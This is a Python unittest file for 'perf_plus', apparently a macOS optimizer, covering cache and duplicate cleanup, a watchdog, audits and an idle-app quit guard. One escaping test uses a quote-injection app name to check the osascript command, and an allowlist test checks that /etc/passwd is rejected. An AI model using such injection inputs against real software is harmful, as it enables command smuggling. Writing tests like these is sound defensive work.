"""Tests for sys_optimizer.perf_plus (stdlib unittest, Linux-safe)."""
import json
import os
import sys
import tempfile
import time
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "lib"))
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "src"))
try:
    from sys_optimizer import perf_plus as pp
except ImportError:  # VM layout: perf_plus.py sits beside this test
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import perf_plus as pp

# Explicit replay clock: these historical fixture records must not depend on wall time.
WEEK_END = time.mktime(time.strptime("2026-12-18 23:55:00", "%Y-%m-%d %H:%M:%S"))

PROCS = {"top_coalitions": [
    {"name": "Safari.app", "phys_footprint_mb": 1234.4, "cpu_pct": 12.3,
     "procs": 9, "category": "browser"},
    {"name": "Cursor", "phys_footprint_mb": 800.0, "cpu_pct": 40.0,
     "procs": 5, "category": "dev"},
]}


class CulpritTests(unittest.TestCase):
    def test_thresholds(self):
        self.assertTrue(pp.should_name_culprit(2, 80, 0))
        self.assertTrue(pp.should_name_culprit(1, 29, 0))
        self.assertTrue(pp.should_name_culprit(1, 80, 100 * 1024 * 1024))
        self.assertFalse(pp.should_name_culprit(1, 44, 0))
        self.assertFalse(pp.should_name_culprit(None, None, None))

    def test_format(self):
        self.assertEqual(pp.format_culprit(PROCS),
                         "culprit=Safari:1234MB,cpu=12%")
        self.assertIsNone(pp.format_culprit({"top_coalitions": []}))
        self.assertIsNone(pp.format_culprit(None))

    def test_suffix_and_swap_parse(self):
        self.assertEqual(pp.parse_swap_bytes("x | swap=1424.75M | y"),
                         int(1424.75 * 1024 ** 2))
        self.assertEqual(pp.culprit_log_suffix(PROCS, 1, 44), "")
        self.assertIn("culprit=Safari",
                      pp.culprit_log_suffix(PROCS, 2, 44))
        grown = pp.culprit_log_suffix(
            PROCS, 1, 44, swap_used_bytes=int(1600 * 1024 ** 2),
            prev_log_line="swap=1400.0M")
        self.assertIn("culprit=Safari", grown)


class DevCacheTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.home = os.path.join(self.tmp, "home")
        self.cache = os.path.join(self.home, "Library", "Caches", "Homebrew")
        self.proj = os.path.join(self.home, "Documents", "oldproj")
        os.makedirs(os.path.join(self.cache, "oldpkg"))
        os.makedirs(os.path.join(self.proj, "node_modules", "dep"))
        os.makedirs(os.path.join(self.proj, ".git"))
        for p in (os.path.join(self.cache, "oldpkg", "f.bin"),
                  os.path.join(self.proj, "node_modules", "dep", "i.js")):
            with open(p, "wb") as fh:
                fh.write(b"x" * 4096)
        self.now = time.time()
        old = self.now - 40 * 86400
        for p in (os.path.join(self.cache, "oldpkg"),
                  os.path.join(self.proj, "node_modules")):
            for root, dirs, files in os.walk(p):
                for name in dirs + files:
                    os.utime(os.path.join(root, name), (old, old))
            os.utime(p, (old, old))

    def scan(self, dirty=False):
        return pp.scan_dev_caches(
            now=self.now, home=self.home,
            cache_roots=[("homebrew_cache", self.cache)],
            project_roots=[os.path.join(self.home, "Documents")],
            size_fn=lambda p: 5000,
            git_dirty_fn=lambda repo: dirty)

    def test_dry_run_manifest_never_deletes(self):
        m = self.scan()
        self.assertTrue(m["dry_run"])
        self.assertEqual(m["item_count"], 2)
        self.assertTrue(os.path.isdir(os.path.join(self.cache, "oldpkg")))
        self.assertTrue(os.path.isdir(os.path.join(self.proj, "node_modules")))

    def test_git_dirty_gate(self):
        m = self.scan(dirty=True)
        paths = [i["path"] for i in m["items"]]
        self.assertFalse(any("node_modules" in p for p in paths))
        self.assertTrue(any(s["why"] == "git_dirty_or_unknown"
                            for s in m["skipped"]))

    def test_age_gate_and_allowlist(self):
        os.utime(os.path.join(self.cache, "oldpkg"), (self.now, self.now))
        m = self.scan()
        self.assertFalse(any("oldpkg" in i["path"] for i in m["items"]))
        self.assertFalse(pp.is_allowlisted("/etc/passwd", [self.cache]))
        self.assertTrue(pp.is_allowlisted(
            os.path.join(self.cache, "oldpkg"), [self.cache]))

    def test_apply_requires_confirm_and_trashes_with_undo(self):
        m = self.scan()
        refused = pp.apply_dev_cache_manifest(m, confirm=False)
        self.assertFalse(refused["applied"])
        self.assertTrue(os.path.isdir(os.path.join(self.cache, "oldpkg")))
        trash = os.path.join(self.tmp, "Trash")
        undo = os.path.join(self.tmp, "undo")
        with mock.patch.object(pp, "git_is_dirty", return_value=False), \
             mock.patch.object(pp, "_cache_directory_open", return_value=False):
            res = pp.apply_dev_cache_manifest(m, confirm=True, trash_dir=trash,
                                              undo_dir=undo, now=self.now,
                                              home=self.home)
        self.assertTrue(res["applied"])
        self.assertEqual(len(res["moved"]), 2)
        self.assertFalse(os.path.exists(os.path.join(self.cache, "oldpkg")))
        with open(res["undo_manifest"]) as fh:
            self.assertEqual(len(json.load(fh)["moved"]), 2)


class WatchdogTests(unittest.TestCase):
    def test_episode_logic(self):
        with tempfile.TemporaryDirectory() as tmp:
            log = os.path.join(tmp, "x.log")
            stamp = os.path.join(tmp, "stamp.json")
            notes = []
            notify = lambda t, b: notes.append((t, b))
            with open(log, "w") as fh:
                fh.write("hi\n")
            now = time.time()
            os.utime(log, (now - 2000, now - 2000))
            r1 = pp.watchdog_check(log, stamp, now=now, notify_fn=notify)
            self.assertEqual(r1["action"], "alert")
            r2 = pp.watchdog_check(log, stamp, now=now + 60, notify_fn=notify)
            self.assertEqual(r2["action"], "none")  # once per episode
            os.utime(log, (now + 120, now + 120))
            r3 = pp.watchdog_check(log, stamp, now=now + 120,
                                   notify_fn=notify)
            self.assertEqual(r3["action"], "recovered")
            self.assertEqual(len(notes), 2)

    def test_dry_run_no_stamp(self):
        with tempfile.TemporaryDirectory() as tmp:
            stamp = os.path.join(tmp, "s.json")
            r = pp.watchdog_check(os.path.join(tmp, "missing.log"), stamp,
                                  now=time.time(), dry_run=True)
            self.assertEqual(r["action"], "alert")
            self.assertFalse(os.path.exists(stamp))

    def test_rotate(self):
        with tempfile.TemporaryDirectory() as tmp:
            log = os.path.join(tmp, "x.log")
            with open(log, "wb") as fh:
                fh.write(b"y" * 2048)
            self.assertFalse(pp.rotate_log(log, max_bytes=4096)["rotated"])
            self.assertTrue(pp.rotate_log(log, max_bytes=1024)["rotated"])
            self.assertTrue(os.path.exists(log + ".1.gz"))
            self.assertEqual(os.path.getsize(log), 0)

    def test_plist(self):
        plist = pp.watchdog_plist()
        self.assertIn("--watchdog", plist)
        self.assertIn("StartInterval", plist)


class PerfAuditTests(unittest.TestCase):
    def test_dns_threshold(self):
        self.assertFalse(pp.dns_recommendation(
            50, {"1.1.1.1": 45})["recommend_switch"])  # 10% only
        rec = pp.dns_recommendation(50, {"1.1.1.1": 30, "8.8.8.8": 40})
        self.assertTrue(rec["recommend_switch"])
        self.assertEqual(rec["best_candidate"], "1.1.1.1")
        self.assertFalse(rec["auto_switch"])

    def test_pmset_and_floor_and_login(self):
        settings = pp.parse_pmset(" lowpowermode 0\n powernap 1\n womp 1\n")
        findings = pp.audit_pmset(settings, profile="eco")
        self.assertEqual({f["setting"] for f in findings},
                         {"lowpowermode", "powernap", "womp"})
        self.assertTrue(pp.free_space_finding(10, 100)["below_floor"])
        self.assertFalse(pp.free_space_finding(50, 100)["below_floor"])
        items = pp.audit_login_items([
            {"name": "com.apple.Safari", "path": "/x"},
            {"name": "com.example.heavy", "path": "/y"}])
        self.assertEqual(len(items), 1)

    def test_collect_audit_report_only(self):
        def runner(argv):
            if argv[:2] == ["scutil", "--dns"]:
                return 0, "nameserver[0] : 192.168.1.1\n"
            if argv[:2] == ["pmset", "-g"]:
                return 0, " lowpowermode 0\n womp 0\n"
            return 0, ""
        audit = pp.collect_perf_audit(
            profile="balanced", runner=runner, home="/nonexistent-home",
            dns_measure_fn=lambda ip: 20.0 if ip == "1.1.1.1" else 50.0,
            disk_usage_fn=lambda p: type("U", (), {
                "free": 50, "total": 100, "used": 50})())
        self.assertTrue(audit["report_only"])
        dns = [f for f in audit["findings"] if f["area"] == "dns"][0]
        self.assertTrue(dns["recommend_switch"])


if __name__ == "__main__":
    unittest.main()


class AutoCleanTests(unittest.TestCase):
    def test_tier_classification(self):
        self.assertEqual(pp.classify_tier(
            "/Users/x/Library/Caches/Homebrew/old", "homebrew_cache", 40), "A")
        self.assertEqual(pp.classify_tier(
            "/Users/x/Documents/proj/node_modules", "node_modules", 40), "A")
        self.assertEqual(pp.classify_tier(
            "/Users/x/Documents/thesis.docx", "duplicate_files", 90), "C")
        self.assertEqual(pp.classify_tier(
            "/x/docker", "docker_images", 90), "B")
        self.assertEqual(pp.classify_tier(
            "/x/snap", "apfs_snapshots", 90), "B")
        self.assertEqual(pp.classify_tier(
            "/x/cache", "yarn_cache", 5), "C")  # too recent
        self.assertEqual(pp.classify_tier(
            "/x/node_modules", "node_modules", 90, git_dirty=True), "C")

    def test_due_cadence_and_pressure(self):
        now = 1_000_000_000.0
        state = {"last_auto_clean_epoch": now - 3600,
                 "last_weekly_epoch": now - 3600}
        self.assertFalse(pp.auto_clean_due(state, now)["due"])
        state["last_auto_clean_epoch"] = now - 7 * 3600
        due = pp.auto_clean_due(state, now, disk_free_pct=10)
        self.assertTrue(due["due"])
        self.assertTrue(due["disk_pressure_report"])
        self.assertEqual(due["budget_bytes"], pp.AUTO_CLEAN_BUDGET_BYTES)

    def test_cycle_budget_report_and_apply(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "state.json")
            manifest = {"items": [
                {"path": "/c/old", "category": "yarn_cache",
                 "size_bytes": 300 * 1024 ** 2, "age_days": 60},
                {"path": "/d/img", "category": "docker_images",
                 "size_bytes": 900 * 1024 ** 2, "age_days": 60}]}
            applied = []
            def fake_apply(m, confirm=False, now=None):
                applied.append(m)
                return {"freed_bytes": m["total_bytes"],  # even an old adapter may not claim this
                        "moved": [{"size_bytes": m["total_bytes"], "state": "verified",
                                   "postcheck": {"ok": True}}]}
            now = time.time()
            rep = pp.auto_clean_cycle(
                now=now, cfg={"PERF_PLUS_AUTO_CLEAN": "report"},
                state_path=state, scan_fn=lambda **kw: manifest,
                apply_fn=fake_apply)
            self.assertTrue(rep["report_only"])
            self.assertEqual(applied, [])  # report mode never applies
            self.assertEqual(rep["manifest"]["item_count"], 1)  # Tier B out
            # reset cadence, then enabled apply
            with open(state, "w") as fh:
                json.dump({"last_auto_clean_epoch": 0,
                           "last_weekly_epoch": now}, fh)
            res = pp.auto_clean_cycle(
                now=now, cfg={}, state_path=state,
                scan_fn=lambda **kw: manifest, apply_fn=fake_apply)
            self.assertEqual(len(applied), 1)
            self.assertEqual(res["actions"], ["auto_clean_staged:314572800bytes"])
            self.assertEqual(res["applied"]["freed_bytes"], 0)
            # disabled config
            off = pp.auto_clean_cycle(
                now=now, cfg={"PERF_PLUS_AUTO_CLEAN": "0"},
                state_path=state, scan_fn=lambda **kw: manifest)
            self.assertFalse(off["ran"])


class AutonomyTests(unittest.TestCase):
    def test_governor_hysteresis_and_cooldown(self):
        now = 1_000_000.0
        d1 = pp.governor_auto_decision("balanced", "performance", {}, now)
        self.assertFalse(d1["switch"])
        d2 = pp.governor_auto_decision("balanced", "performance",
                                       d1["state"], now + 300)
        self.assertTrue(d2["switch"])
        d3 = pp.governor_auto_decision("performance", "balanced",
                                       d2["state_if_applied"], now + 600)
        self.assertFalse(d3["switch"])  # cooldown, no flap
        eco = pp.governor_auto_decision("performance", "eco",
                                        d2["state_if_applied"], now + 600)
        self.assertTrue(eco["switch"])  # safety switches immediately

    def test_manual_profile_respected(self):
        now = 1_000_000.0
        d = pp.governor_auto_decision("balanced", "performance", {}, now,
                                      mode="manual",
                                      active_updated_epoch=now - 3600)
        self.assertFalse(d["switch"])

    def test_weekly_summary(self):
        lines = [
            "2026-12-18 10:00:00 | free=44% | batt=80%(AC) | actions=noop",
            "2026-12-18 11:00:00 | free=25% | batt=70%(batt) | "
            "actions=auto_clean:512MB | culprit=Safari:1234MB,cpu=12%",
            "2026-12-18 12:00:00 | free=40% | batt=65%(batt) | "
            "actions=auto_clean:1.0GB | culprit=Safari:1100MB,cpu=9%",
        ]
        s = pp.build_weekly_summary(lines, pending_approvals=2, now=WEEK_END)
        self.assertIsNone(s["space_freed_mb"])
        self.assertEqual(s["storage"]["legacy_unverified_events"], 2)
        self.assertEqual(s["top_culprits"][0]["name"], "Safari")
        self.assertEqual(s["free_ram_pct"]["min"], 25)
        with tempfile.TemporaryDirectory() as tmp:
            notes = []
            r = pp.weekly_summary_cycle(
                WEEK_END, lines,
                state_path=os.path.join(tmp, "st.json"),
                summary_dir=tmp, notify_fn=lambda t, b: notes.append(b),
                pending_approvals=2)
            self.assertTrue(r["ran"])
            self.assertTrue(os.path.exists(r["path"]))
            self.assertEqual(len(notes), 1)
            r2 = pp.weekly_summary_cycle(
                WEEK_END, lines,
                state_path=os.path.join(tmp, "st.json"), summary_dir=tmp)
            self.assertFalse(r2["ran"])


class RamGuardTests(unittest.TestCase):
    NOW = 1_800_000_000.0

    def setUp(self):
        from idle_guard_fixture import freeze
        freeze(self,self.NOW)

    def procs(self, rows=None):
        from idle_guard_fixture import sample
        values = rows if rows is not None else [
            {"name": "Safari.app", "coalition_key": "coalition:safari:1",
             "phys_footprint_mb": 1800.0, "cpu_pct": 0.5,
             "category": "browser"},
            {"name": "Cursor", "coalition_key": "coalition:cursor:2",
             "phys_footprint_mb": 3000.0, "cpu_pct": 0.5,
             "category": "dev"},
        ]
        return {"top_coalitions":[sample(r,self.NOW) for r in values]}

    def idle(self, ago=1200):
        from idle_guard_fixture import history
        return {k:history(k,self.NOW,ago) for k in ("coalition:safari:1","coalition:cursor:2")}

    def cycle(self, tmp, **kw):
        notes, quits = [], []
        defaults = dict(
            now=self.NOW, processes=self.procs(), pressure=1, free_pct=25,
            cfg={}, frontmost="Finder",
            notify_fn=lambda t, b: notes.append((t, b)),
            quit_runner=lambda argv: quits.append(argv) or 0,
            # Clean app-protection evidence: the pre-quit gate now
            # requires it (uncertain -> notify instead of quit). The
            # live probe itself is covered in test_app_protection.py.
            protection_probe=lambda cand: {
                "children": [], "established_connections": 0,
                "has_unsaved_changes": False, "uncertain": []},
            state_path=os.path.join(tmp, "rg_state.json"),
            allowlist_path=os.path.join(tmp, "allow.json"),
            idle_state_path=os.path.join(tmp, "idle.json"))
        defaults.update(kw)
        with open(defaults["idle_state_path"], "w") as fh:
            json.dump(self.idle(), fh)
        return pp.ram_guard_cycle(**defaults), notes, quits

    def test_alert_thresholds(self):
        self.assertTrue(pp.should_ram_guard_alert(1, 29, 0))
        self.assertTrue(pp.should_ram_guard_alert(2, 80, 0))
        self.assertTrue(pp.should_ram_guard_alert(
            1, 80, 128 * 1024 * 1024))
        self.assertFalse(pp.should_ram_guard_alert(1, 44, 0))
        self.assertFalse(pp.should_ram_guard_alert(
            1, 44, 64 * 1024 * 1024))  # culprit threshold, not guard

    def test_alert_notify_with_culprit_and_cooldown(self):
        with tempfile.TemporaryDirectory() as tmp:
            # notify-only mode isolates alert from quit
            r, notes, quits = self.cycle(
                tmp, cfg={"PERF_PLUS_RAM_GUARD": "notify"})
            self.assertIn("ram_guard_alert:25%", r["actions"])
            self.assertEqual(len(notes), 1)
            self.assertIn("Cursor", notes[0][1])  # top culprit named
            self.assertEqual(quits, [])
            r2, notes2, _ = self.cycle(
                tmp, now=self.NOW + 300,
                cfg={"PERF_PLUS_RAM_GUARD": "notify"})
            self.assertNotIn("ram_guard_alert:25%", r2["actions"])
            self.assertEqual(notes2, [])  # 10-min cooldown

    def test_quit_gates_happy_path_max_one(self):
        with tempfile.TemporaryDirectory() as tmp:
            r, notes, quits = self.cycle(tmp)
            # Safari quit (allowlisted+idle); Cursor protected despite bigger
            self.assertEqual(len(quits), 1)
            self.assertIn("ram_guard_quit_requested:Safari:1800MB", r["actions"])
            self.assertTrue(r["quit_requested"]); self.assertIsNone(r["quit_followup"])
            self.assertEqual(
                quits[0],
                ["/usr/bin/osascript", "-e",
                 'tell application "Safari" to quit'])
            self.assertEqual(len(notes), 1)  # combined single message

    def test_no_quit_when_ram_healthy(self):
        with tempfile.TemporaryDirectory() as tmp:
            r, notes, quits = self.cycle(tmp, free_pct=50, pressure=1)
            self.assertEqual(quits, [])
            self.assertEqual(r["actions"], [])

    def test_protected_frontmost_allowlist_gates(self):
        allow = ["Safari", "Cursor", "Finder"]
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(), self.idle(), self.NOW, allow,
            frontmost="Safari", free_pct=25, pressure=1)
        self.assertIsNone(cand)  # Safari frontmost, Cursor protected
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(), self.idle(), self.NOW, [],
            frontmost="Finder", free_pct=25, pressure=1)
        self.assertIsNone(cand)  # empty allowlist disables
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(), self.idle(ago=600), self.NOW, allow,
            frontmost="Finder", free_pct=25, pressure=1)
        self.assertIsNone(cand)  # idle <15m
        small = self.procs([{"name": "Spotify",
                             "coalition_key": "coalition:safari:1",
                             "phys_footprint_mb": 400.0, "cpu_pct": 0.5,
                             "category": "media"}])
        cand = pp.select_ram_guard_quit_candidate(
            small, self.idle(), self.NOW, ["Spotify"],
            frontmost="Finder", free_pct=25, pressure=1)
        self.assertIsNone(cand)  # <=500MB
        sysrow = self.procs([{"name": "Safari",
                              "coalition_key": "coalition:safari:1",
                              "phys_footprint_mb": 1800.0, "cpu_pct": 0.5,
                              "category": "system"}])
        cand = pp.select_ram_guard_quit_candidate(
            sysrow, self.idle(), self.NOW, allow,
            frontmost="Finder", free_pct=25, pressure=1)
        self.assertIsNone(cand)  # system category

    def test_quit_cooldown_and_kill_switch(self):
        with tempfile.TemporaryDirectory() as tmp:
            r, _, quits = self.cycle(tmp)
            self.assertEqual(len(quits), 1)
            r2, _, quits2 = self.cycle(tmp, now=self.NOW + 600)
            self.assertEqual(quits2, [])  # 30-min quit cooldown
            r3, notes3, quits3 = self.cycle(
                tmp, now=self.NOW + 7200,
                cfg={"PERF_PLUS_RAM_GUARD": "0"})
            self.assertFalse(r3["ran"])
            self.assertEqual(quits3, [])
            self.assertEqual(notes3, [])

    def test_quit_command_escaping_no_kill(self):
        argv = pp.build_quit_argv('Evil"App\\x')
        self.assertEqual(argv[0], "/usr/bin/osascript")
        self.assertIn('tell application "Evil\\"App\\\\x" to quit', argv[2])
        self.assertNotIn("kill", " ".join(argv).lower().replace(
            "skill", ""))

    def test_allowlist_default_created_and_empty_disables(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "allow.json")
            lst = pp.load_ram_guard_allowlist(path)
            self.assertIn("Safari", lst)
            self.assertTrue(os.path.exists(path))
            with open(path, "w") as fh:
                json.dump({"allowlist": []}, fh)
            self.assertEqual(pp.load_ram_guard_allowlist(path), [])

    def test_quiet_alerts_suppress_notify_not_log(self):
        with tempfile.TemporaryDirectory() as tmp:
            r, notes, quits = self.cycle(
                tmp, cfg={"QUIET_ALERTS": 1,
                          "PERF_PLUS_RAM_GUARD": "notify"})
            self.assertIn("ram_guard_alert:25%", r["actions"])
            self.assertEqual(notes, [])

    def test_top_ranked_subset_does_not_verify_previous_quit(self):
        with tempfile.TemporaryDirectory() as tmp:
            r, _, quits = self.cycle(tmp)
            self.assertEqual(len(quits), 1)
            gone = self.procs([self.procs()["top_coalitions"][1]])
            r2, _, _ = self.cycle(tmp, now=self.NOW + 300, processes=gone,
                                  free_pct=50)
            self.assertIn("ram_guard_quit_unverified:Safari", r2["actions"])
            self.assertIsNone(r2["quit_followup"]["memory_gain_attributed_mb"])
            self.assertIn("pending_quit", pp._load_state(os.path.join(tmp,"rg_state.json")))

    def test_codex_chatgpt_notify_only_never_quit(self):
        rows = [
            {"name": "Codex", "coalition_key": "coalition:safari:1",
             "phys_footprint_mb": 4000.0, "cpu_pct": 0.5, "category": "dev"},
            {"name": "ChatGPT", "coalition_key": "coalition:cursor:2",
             "phys_footprint_mb": 3000.0, "cpu_pct": 0.5,
             "category": "dev"},
        ]
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(rows), self.idle(), self.NOW,
            ["Codex", "ChatGPT"], frontmost="Finder",
            free_pct=20, pressure=2)
        self.assertIsNone(cand)
        self.assertNotIn("Codex", pp.RAM_GUARD_DEFAULT_ALLOWLIST)
        self.assertNotIn("ChatGPT", pp.RAM_GUARD_DEFAULT_ALLOWLIST)
        # ...but culprit notification still names them
        with tempfile.TemporaryDirectory() as tmp:
            r, notes, quits = self.cycle(
                tmp, processes=self.procs(rows), free_pct=20,
                cfg={"PERF_PLUS_RAM_GUARD": "notify"})
            self.assertIn("Codex", notes[0][1])
            self.assertEqual(quits, [])

    def test_xcode_terminal_eligible(self):
        rows = [
            {"name": "Xcode", "coalition_key": "coalition:safari:1",
             "phys_footprint_mb": 2500.0, "cpu_pct": 0.5,
             "category": "dev"},
            {"name": "Terminal", "coalition_key": "coalition:cursor:2",
             "phys_footprint_mb": 900.0, "cpu_pct": 0.5,
             "category": "dev"},
        ]
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(rows), self.idle(), self.NOW,
            pp.RAM_GUARD_DEFAULT_ALLOWLIST, frontmost="Finder",
            free_pct=25, pressure=1)
        self.assertEqual(cand["display_name"], "Xcode")  # biggest, max 1
        self.assertIn("Xcode", pp.RAM_GUARD_DEFAULT_ALLOWLIST)
        self.assertIn("Terminal", pp.RAM_GUARD_DEFAULT_ALLOWLIST)

    def test_quit_failure_logged_no_force(self):
        with tempfile.TemporaryDirectory() as tmp:
            attempted = []
            r, notes, quits = self.cycle(
                tmp,
                quit_runner=lambda argv: attempted.append(argv) or 1)
            self.assertIn("ram_guard_quit_failed:Safari", r["actions"])
            self.assertEqual(len(attempted), 1)

    def test_siri_eligible_apple_system_never(self):
        rows = [
            {"name": "Siri", "coalition_key": "coalition:safari:1",
             "phys_footprint_mb": 131.0, "cpu_pct": 0.5,
             "category": "system"},
            {"name": "WindowServer", "coalition_key": "coalition:cursor:2",
             "phys_footprint_mb": 2080.0, "cpu_pct": 0.5,
             "category": "system"},
        ]
        # Siri: explicit user exception, per-app 100MB gate, even though
        # category may read system. Protected check must not block Siri.
        cand = pp.select_ram_guard_quit_candidate(
            self.procs(rows), self.idle(), self.NOW,
            pp.RAM_GUARD_DEFAULT_ALLOWLIST, frontmost="Finder",
            free_pct=25, pressure=1)
        self.assertIsNotNone(cand)
        self.assertEqual(cand["display_name"], "Siri")
        self.assertIn("Siri", pp.RAM_GUARD_DEFAULT_ALLOWLIST)
        self.assertIn("Safari", pp.RAM_GUARD_DEFAULT_ALLOWLIST)
        # Apple system processes never, even if allowlisted by mistake
        for sysname in ("WindowServer", "Finder", "Dock", "kernel_task",
                        "Control Centre", "loginwindow", "coreaudiod",
                        "launchd", "XprotectService", "distnoted",
                        "cfprefsd", "assistantd"):
            row = [{"name": sysname,
                    "coalition_key": "coalition:safari:1",
                    "phys_footprint_mb": 2000.0, "cpu_pct": 0.5,
                    "category": "system"}]
            cand = pp.select_ram_guard_quit_candidate(
                self.procs(row), self.idle(), self.NOW, [sysname],
                frontmost="ChatGPT", free_pct=20, pressure=2)
            self.assertIsNone(cand, sysname)


class DuplicateCleanerTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.home = os.path.join(self.tmp, "home")
        for d in ("Downloads", "Desktop", "Documents", "Pictures",
                  "Library", ".hidden"):
            os.makedirs(os.path.join(self.home, d))
        self.now = time.time()

    def write(self, rel, data):
        p = os.path.join(self.home, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        old = self.now - 86400
        os.utime(p, (old, old))
        return p

    def seed_dup_state(self, path):
        with open(path, "w") as fh:
            json.dump({"dup_crosscheck_v1": int(self.now - 86400)}, fh)

    def test_exact_hash_keep_one_priority(self):
        data = b"A" * (2 * 1024 * 1024)
        self.write("Downloads/report.pdf", data)
        keep = self.write("Documents/report.pdf", data)
        self.write("Desktop/other.pdf", b"B" * (2 * 1024 * 1024))
        cands = pp.scan_duplicate_candidates(home=self.home)
        groups = pp.find_exact_duplicates(cands)
        self.assertEqual(len(groups), 1)
        kept, remove = pp.plan_exact_dup_removal(groups)
        self.assertEqual([k["path"] for k in kept], [keep])  # Documents wins
        self.assertEqual(len(remove), 1)
        self.assertIn("Downloads", remove[0]["path"])

    def test_scope_exclusions(self):
        data = b"C" * (2 * 1024 * 1024)
        self.write("Library/big.bin", data)
        self.write(".hidden/big.bin", data)
        self.write("Documents/repo/.git/config", data)
        self.write("Documents/repo/file.bin", data)
        # repo dir has .git -> whole repo skipped; create marker properly
        self.write("Documents/MyApp.app/Contents/big.bin", data)
        self.write("Documents/empty.bin", b"")  # 0-byte marker, excluded
        cands = pp.scan_duplicate_candidates(home=self.home)
        paths = [c["path"] for c in cands]
        self.assertFalse(any("Library" in p for p in paths))
        self.assertFalse(any(".hidden" in p for p in paths))
        self.assertFalse(any(".app" in p for p in paths))
        self.assertFalse(any("empty.bin" in p for p in paths))

    def test_cycle_trash_undo_budget_killswitch(self):
        data = b"D" * (2 * 1024 * 1024)
        self.write("Downloads/a.mp4", data)
        self.write("Movies/a.mp4", data) if os.path.isdir(
            os.path.join(self.home, "Movies")) else None
        os.makedirs(os.path.join(self.home, "Movies"), exist_ok=True)
        self.write("Movies/a.mp4", data)
        trash = os.path.join(self.tmp, "Trash")
        undo = os.path.join(self.tmp, "undo")
        state = os.path.join(self.tmp, "state.json")
        self.seed_dup_state(state)
        r = pp.dup_clean_cycle(
            now=self.now, cfg={}, home=self.home, state_path=state,
            trash_dir=trash, undo_dir=undo,
            dhash_fn=lambda p: None, dims_fn=lambda p: (0, 0))
        self.assertTrue(r["ran"])
        self.assertEqual(len(r["moved"]), 1)
        self.assertIn("dup_plan:exact:1files:2097152bytes", r["actions"])
        self.assertIn("dup_staged:exact:1files:2097152bytes", r["actions"])
        self.assertEqual(r["staged_bytes"], 2 * 1024 ** 2)
        self.assertEqual(r["freed_bytes"], 0)
        with open(r["undo_manifest"]) as fh:
            self.assertEqual(len(json.load(fh)["moved"]), 1)
        # weekly cadence: immediate second run not due
        r2 = pp.dup_clean_cycle(now=self.now + 3600, cfg={},
                                home=self.home, state_path=state)
        self.assertFalse(r2["ran"])
        # kill-switch
        r3 = pp.dup_clean_cycle(
            now=self.now + 8 * 86400,
            cfg={"PERF_PLUS_DUP_CLEAN": "0"}, home=self.home,
            state_path=state)
        self.assertFalse(r3["ran"])

    def test_image_dhash_strict_and_keep_highest_res(self):
        base = [[200 - x * 10 for x in range(9)] for _ in range(8)]
        same = [row[:] for row in base]
        same[0][0] = 199  # tiny change, still same dhash direction
        different = [[x * 20 for x in range(9)] for _ in range(8)]
        self.assertEqual(pp.hamming(pp.dhash_from_gray(base),
                                    pp.dhash_from_gray(same)), 0)
        self.assertGreater(pp.hamming(pp.dhash_from_gray(base),
                                      pp.dhash_from_gray(different)), 5)
        images = [
            {"path": "/h/Pictures/small.jpg", "size_bytes": 200000,
             "mtime": 1, "rank": 1, "is_image": True},
            {"path": "/h/Pictures/big.jpg", "size_bytes": 900000,
             "mtime": 2, "rank": 1, "is_image": True},
            {"path": "/h/Pictures/other.jpg", "size_bytes": 500000,
             "mtime": 3, "rank": 1, "is_image": True},
        ]
        grays = {"small.jpg": base, "big.jpg": same,
                 "other.jpg": different}
        dims = {"small.jpg": (800, 600), "big.jpg": (4000, 3000),
                "other.jpg": (2000, 1500)}
        keep, remove, hashed = pp.plan_image_dup_removal(
            images,
            dhash_fn=lambda p: pp.dhash_from_gray(
                grays[os.path.basename(p)]),
            dims_fn=lambda p: dims[os.path.basename(p)])
        self.assertEqual(hashed, 3)
        self.assertEqual([k["path"] for k in keep],
                         ["/h/Pictures/big.jpg"])  # highest res kept
        self.assertEqual([r["path"] for r in remove],
                         ["/h/Pictures/small.jpg"])

    def test_image_decoder_missing_fallback(self):
        images = [{"path": "/h/Pictures/a.jpg", "size_bytes": 200000,
                   "mtime": 1, "rank": 1, "is_image": True}]
        keep, remove, hashed = pp.plan_image_dup_removal(
            images, dhash_fn=lambda p: None, dims_fn=lambda p: (0, 0))
        self.assertEqual((keep, remove, hashed), ([], [], 0))
        # no minimum size: KB images scanned too
        self.write("Pictures/tiny.jpg", b"x" * 5000)
        self.write("Pictures/ok.jpg", b"x" * 150000)
        cands = pp.scan_duplicate_candidates(home=self.home)
        paths = [c["path"] for c in cands]
        self.assertTrue(any("tiny.jpg" in p for p in paths))
        self.assertTrue(any("ok.jpg" in p for p in paths))

    def test_weekly_summary_ram_and_dup_metrics(self):
        lines = [
            "2026-12-18 10:00:00 | free=25% | batt=80%(AC) | "
            "actions=ram_guard_alert:25%,ram_guard_quit:Safari:1800MB",
            "2026-12-18 11:00:00 | free=40% | batt=70%(batt) | "
            "actions=dup_clean:3files:512MB,dup_img_clean:2:256MB,"
            "auto_clean:1.0GB",
        ]
        s = pp.build_weekly_summary(lines, now=WEEK_END)
        self.assertEqual(s["ram_guard"]["alerts"], 1)
        self.assertIsNone(s["ram_guard"]["quit_mb_total"])
        self.assertEqual(s["ram_guard"]["quit_requests"],[{"name":"Safari","pre_request_footprint_mb":1800}])
        self.assertEqual(s["ram_guard"]["apps_observed_exited"],[])
        self.assertEqual(s["duplicates"]["exact_files"], 0)
        self.assertEqual(s["duplicates"]["image_files"], 0)
        self.assertEqual(s["storage"]["legacy_unverified_events"], 3)
        self.assertIsNone(s["space_freed_mb"])

    def test_project_worktree_excluded(self):
        data = b"E" * (2 * 1024 * 1024)
        # worktree: .git is a FILE, not a directory
        self.write("deadly-roads-graphics/.git",
                   b"gitdir: /elsewhere/.git/worktrees/x")
        self.write("deadly-roads-graphics/docs/shot.png", data)
